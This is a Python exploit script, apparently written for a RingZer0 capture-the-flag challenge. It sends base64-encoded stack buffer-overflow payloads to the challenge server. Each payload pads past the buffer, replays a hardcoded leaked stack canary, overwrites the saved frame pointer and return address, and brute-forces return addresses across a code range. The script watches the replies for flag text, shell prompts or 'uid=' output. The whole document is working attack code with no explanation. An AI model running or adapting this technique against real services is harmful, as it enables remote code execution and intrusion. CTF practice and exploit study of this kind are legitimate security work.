#!/usr/bin/env python3
import base64
import re
import socket
import struct
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10234
OFF_CANARY = 520
CANARY = bytes.fromhex("00ab31cca2ee43db")
SAVED_RBP = 0x00007FFFF81869B0
ORIG_RET = 0x400D44


def recv_prompt(sock):
    data = b""
    sock.settimeout(8)
    while b"Please enter your base 64 string:" not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data


def query(payload, timeout=1.0):
    with socket.create_connection((HOST, PORT), timeout=8) as sock:
        recv_prompt(sock)
        sock.sendall(base64.b64encode(payload) + b"\n")
        sock.settimeout(timeout)
        data = b""
        while True:
            try:
                chunk = sock.recv(8192)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
            time.sleep(0.02)
        return data


def payload(ret, rbp=SAVED_RBP):
    return b"A" * OFF_CANARY + CANARY + struct.pack("<Q", rbp) + struct.pack("<Q", ret)


def interesting(data):
    text = data.decode("latin1", errors="replace")
    return bool(re.search(r"FLAG-|flag|RingZer0|Good|sh-|bash|uid=|/bin", text, re.I))


def main():
    for label, ret in [("orig", ORIG_RET), ("orig_minus_1", ORIG_RET - 1), ("mainish", 0x400D00)]:
        try:
            data = query(payload(ret))
            print(f"=== {label} ret={ret:#x} len={len(data)} thank={b'Thank you' in data} ===")
            print(data[-300:].decode("latin1", errors="replace"))
        except Exception as exc:
            print(f"=== {label} ret={ret:#x} error={type(exc).__name__}: {exc} ===")

    print("=== scan ===")
    for ret in range(0x4008A0, 0x400D60, 1):
        try:
            data = query(payload(ret), timeout=0.35)
        except Exception as exc:
            print(f"{ret:#x} error {type(exc).__name__}")
            continue
        if interesting(data) or len(data) > 120:
            tail = data[-220:].decode("latin1", errors="replace").replace("\n", "\\n")
            print(f"{ret:#x} len={len(data)} thank={b'Thank you' in data} tail={tail}")
            if b"FLAG-" in data:
                break


if __name__ == "__main__":
    main()
